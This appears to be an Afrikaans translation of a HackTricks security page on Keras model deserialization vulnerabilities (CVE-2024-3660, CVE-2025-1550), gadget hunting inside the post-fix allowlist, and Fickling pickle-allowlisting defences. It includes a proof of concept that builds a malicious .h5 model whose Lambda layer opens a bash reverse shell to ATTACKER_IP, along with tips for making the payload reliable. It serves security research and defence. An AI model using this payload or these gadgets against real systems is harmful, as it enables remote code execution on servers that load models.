# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>Keras-modeldeserialisering-RCE en gadget-soektog

{{#include ../banners/hacktricks-training.md}}

Hierdie bladsy som praktiese uitbuitingstegnieke teen die Keras-modeldeserialiseringspyplyn op, verduidelik die interne werking en aanvalsvlak van die inheemse .keras-formaat, en bied ’n navorsernutsgoedstel om model lêerkwesbaarhede (MFV’s) en gadgets ná regstellings te vind.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>Interne werking van die .keras-modelformaat

’n .keras-lêer is ’n ZIP-argief wat ten minste die volgende bevat:<sup>[[1]](#references)</sup>
- metadata.json – algemene inligting (bv. Keras-weergawe)
- config.json – modelargitektuur (primêre aanvalsvlak)
- model.weights.h5 – gewigte in HDF5

config.json stuur rekursiewe deserialisering aan: Keras voer modules in, los klasse/funksies op en rekonstrueer lae/objekte uit woordeboeke waaroor die aanvaller beheer het.<sup>[[1]](#references)</sup>

Voorbeeldsnit vir ’n Dense-laagobjek:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

Deserialisering voer die volgende uit:<sup>[[1]](#references)</sup>
- Module-invoer en simbooloplossing vanaf die module-/class_name-sleutels
- from_config(...) of die aanroep van ’n konstruktor met kwargs waaroor die aanvaller beheer het
- Rekursie na geneste objekte (aktiveringsfunksies, inisialiseerders, beperkings, ens.)

Histories het dit drie primitiewe aan ’n aanvaller gebied wat config.json saamstel:<sup>[[1]](#references)</sup>
- Beheer oor watter modules ingevoer word
- Beheer oor watter klasse/funksies opgelos word
- Beheer oor kwargs wat aan konstruktors/from_config deurgegee word

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – RCE met Lambda-laag-greepkode

Grondoorsaak:
- Verouderde Lambda-deserialisering het ’n Python-funksie uit gemarshallede kode waaroor die aanvaller beheer het, gerekonstrueer: `func_load()` dekodeer die loonvrag vanaf base64, roep `marshal.loads()` aan en skep ’n `FunctionType`. Die greepkode van die gevolglike funksie loop wanneer die Lambda aangeroep word, en laaiers vóór weergawe 2.13 wat geraak is, het nie veilige-modus-kontroles vir verouderde formate afgedwing nie.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

In ’n inheemse Keras v3-argief word die Lambda-funksie voorgestel as ’n `__lambda__`-objek waarvan die `code`-veld gemarshallede kode bevat wat in base64 geënkodeer is:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Keras dwing by verstek `safe_mode=True` af vir die inheemse Keras v3-formaat. Geserialiseerde Python-lambdas in `Lambda` word geblokkeer, tensy ’n gebruiker uitdruklik daarvan afsien met `safe_mode=False`; hierdie beskerming dek verouderde formate nie op dieselfde manier nie.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- Verouderde formate (ouer HDF5-stoorlêers) of ouer kodebasisse dwing moontlik nie moderne kontroles af nie, dus kan aanvalle in die styl van ’n “afgradering” steeds werk wanneer slagoffers ouer laaiers gebruik.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Arbitrêre module-invoer in Keras 3.0.0–3.8.x

Grondoorsaak:
- `_retrieve_class_or_fn` het `importlib.import_module(module)` gebruik op aanvallerbeheerde modulestrings uit `config.json`.
- Impak: ’n Gevorderde `.keras`-argief kon veroorsaak dat `Model.load_model()` modules en funksies wat deur ’n aanvaller gekies is, invoer, met newe-effekte tydens invoer en aanvallerbeheerde argumente, selfs wanneer `safe_mode=True`.<sup>[[1]](#references)[[4]](#references)</sup>

Ontginningsidee:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

Sekuriteitsverbeterings (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- Module-toelaatlys: invoere word beperk tot amptelike ekosisteemmodules: keras, keras_hub, keras_cv, keras_nlp
- Veilige modus by verstek: safe_mode=True blokkeer die onveilige laai van Lambda-geserialiseerde funksies
- Basiese tipekontrole: gedeserialiseerde voorwerpe moet met die verwagte tipes ooreenstem

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>Praktiese uitbuiting: TensorFlow-Keras HDF5 (.h5) Lambda-RCE

Ouer TensorFlow-Keras-ontplooiings aanvaar dalk steeds HDF5-modelleêrs (`.h5`). As ’n aanvaller ’n model kan oplaai wat die bediener later laai of waarop dit afleidings uitvoer, kan ’n kwesbare laaier ’n Lambda-laag met Python-kode wat deur die aanvaller beheer word, deserialiseer, wat dan in die modelwerkvloei van die toepassing uitgevoer kan word.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

Minimale PoC om ’n kwaadwillige .h5 te skep waarvan die Lambda ’n omgekeerde dop uitvoer wanneer die teiken die model aanroep:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

Notas en wenke vir betroubaarheid:
- Snellerpunte verskil volgens formaat en werkvloei; die verwysde skrywe het waargeneem dat die loonvrag twee keer tydens voorspelling uitgevoer is. Behandel newe-effekte as herhaalbaar en maak loonvragte idempotent.<sup>[[7]](#references)</sup>
- Weergawevaspenning: pas die slagoffer se TF/Keras/Python-weergawes by om serialiseringswanpassings te vermy. Bou byvoorbeeld artefakte met Python 3.8 en TensorFlow 2.13.1 as dit is wat die teiken gebruik.<sup>[[7]](#references)</sup>
- Vinnige omgewingsreplikasie:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- Validering: ’n onskadelike loonvrag soos os.system("ping -c 1 YOUR_IP") help om uitvoering te bevestig (bv. deur ICMP met tcpdump waar te neem) voordat daar na ’n omgekeerde dop oorgeskakel word.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>Aanvalsgadget-oppervlak ná die regstelling binne die toelaatlys

Selfs met die Keras-moduletoelaatlys en veilige modus kan toegelate aanroepbare funksies newe-effekte blootlê. Byvoorbeeld, `keras.utils.get_file` laai ’n URL af en skryf dit na die opgestelde kasligging, wat dit ’n kandidaat vir gadget-ontleding maak.<sup>[[1]](#references)[[19]](#references)</sup>

Kandidaat-Lambda-opstelling (valideer die aanroepseine in ’n beheerde toets):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

Belangrike beperking:
- `Lambda.call()` stuur altyd die modelinvoer as die eerste posisionele argument en die opgestelde `arguments` as sleutelwoordargumente. Vir `get_file` vul daardie posisionele waarde `fname` in; ’n wanpassing tussen tensor en pad kan veroorsaak dat hierdie kandidaat misluk voordat enigiets afgelaai word, dus is dit nie ’n gewaarborgde werkende gadget nie.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>ML-pikkel-invoer-toelatingslys vir KI-/ML-modelle (Fickling)

Baie KI-/ML-modelformate (PyTorch `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn-artefakte en ander Python-inheemse formate) bevat Python-pikkeldata. Die bogenoemde verouderde Keras Lambda-pad gebruik eerder saamgestelde funksie-greepkode, dus hou dit ’n afsonderlike deserialiseringsrisiko in. Pikkel-opkodes kan aanvallerbeheerde gedrag tydens deserialisering aanroep, waaronder modelpeutering of RCE, en eenvoudige skandeerders kan nuwe of ongelyste gevaarlike invoere miskyk.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

’n Praktiese, faal-veilige verdediging is om Python se pikkel-deserialiseerder te haak en slegs ’n nagegane stel onskadelike ML-verwante invoere tydens ontpikkeling toe te laat. Trail of Bits se Fickling implementeer hierdie beleid en sluit ’n saamgestelde ML-invoer-toelatingslys in, opgebou uit duisende openbare Hugging Face-pikkels.<sup>[[8]](#references)[[13]](#references)</sup>

Sekuriteitsmodel vir “veilige” invoere (intuïsies saamgevat uit navorsing en praktyk): simbole wat deur ’n pikkel gebruik word, moet gelyktydig aan die volgende voldoen:<sup>[[8]](#references)</sup>
- Mag nie kode uitvoer of uitvoering veroorsaak nie (geen saamgestelde-/bronkodevoorwerpe, opdragte uitvoer, hake, ens.)
- Mag nie arbitrêre eienskappe of items kry/instel nie
- Mag nie ander Python-voorwerpe vanuit die pikkel-VM invoer of verwysings daarna verkry nie
- Mag geen sekondêre deserialiseerders aktiveer nie (bv. marshal, geneste pikkel), selfs nie indirek nie

Aktiveer Fickling se beskerming so vroeg as moontlik tydens prosesopstart sodat enige pikkelladings wat deur raamwerke uitgevoer word (torch.load, joblib.load, ens.) nagegaan word:<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

Wenke vir bedryf:
- Jy kan die hake tydelik deaktiveer/heraktiveer waar nodig:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- As ’n bekende goeie model geblokkeer word, brei die toelatingslys vir jou omgewing uit nadat jy die simbole nagegaan het:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Fickling bied ook algemene looptydbeveiligings as jy fyner beheer verkies:<sup>[[9]](#references)</sup>
  - fickling.always_check_safety() om nagaan vir alle pickle.load() af te dwing
  - with fickling.check_safety(): vir afdwinging binne ’n bepaalde omvang
  - fickling.load(path) / fickling.is_likely_safe(path) vir eenmalige nagaan

- Verkies nie-pikkel-modelformate waar moontlik (bv. SafeTensors).<sup>[[15]](#references)</sup> As jy pikkel moet aanvaar, laat loop laaiers met die minste voorregte, sonder uitgaande netwerktoegang, en dwing die toelatingslys af.

Hierdie toelatingslys-eerste-strategie blokkeer aantoonbaar algemene ML-pikkel-uitbuitingspaaie terwyl dit hoë versoenbaarheid behou. In ToB se maatstaf het Fickling 100% van sintetiese kwaadwillige lêers opgespoor en ongeveer 99% van skoon lêers uit vooraanstaande Hugging Face-bewaarplekke toegelaat.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>Navorser-gereedskapstel

1) Stelselmatige ontdekking van gadgets in toegelate modules

Lys kandidaat-aanroepbares oor keras, keras_nlp, keras_cv en keras_hub op, en prioritiseer dié met lêer-/netwerk-/proses-/omgewingsveranderlike-newe-effekte.<sup>[[1]](#references)</sup>

<details>
<summary>Lys potensieel gevaarlike aanroepbares in toegelate Keras-modules</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) Direkte deserialiseringstoetsing (geen .keras-argief nodig nie)

Voer vervaardigde woordeboeke direk aan Keras-deserialiseerders om te bepaal watter parameters aanvaar word en newe-effekte waar te neem.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Ondersoek oor verskillende weergawes en formate heen

Keras bestaan in verskeie kodebasisse/tydperke met verskillende veiligheidsmaatreëls en formate:<sup>[[1]](#references)</sup>
- TensorFlow se ingeboude Keras: tensorflow/python/keras (verouderd, beplan om dit te verwyder)
- tf-keras: word afsonderlik onderhou
- Keras 3 met veelvuldige agterkante (amptelik): het inheemse .keras bekendgestel

Herhaal toetse oor kodebasisse en formate heen (.keras teenoor verouderde HDF5) om regressies of ontbrekende beveiligingsmaatreëls te ontdek.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Soek na kwesbaarhede in Keras-modeldeserialisering (huntr-blog)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras-PR #20751 – Kontroles by serialisering gevoeg](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – RCE deur deserialisering van Keras Lambda](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Willekeurige module-invoer in Keras (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr-verslag – willekeurige invoer #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr-verslag – willekeurige invoer #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow .h5 Lambda-RCE tot by root](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail of Bits-blog – Fickling se nuwe KI-/masjienleer-skandeerder vir pickle-lêers](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – Beveiliging van KI-/masjienleeromgewings (LEESMY)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Fickling-korpus vir maatstawwe van pickle-skandering](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Agtergrond oor Sleepy Pickle-aanvalle](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensors-projek](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras 2 Lambda-lae laat arbitrêre kode-inspuiting toe](https://kb.cert.org/vuls/id/253266)
- [17] [Keras Lambda-laag-bronkode (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Keras Python-hulpprogramme-bronkode (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras `get_file`-API](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
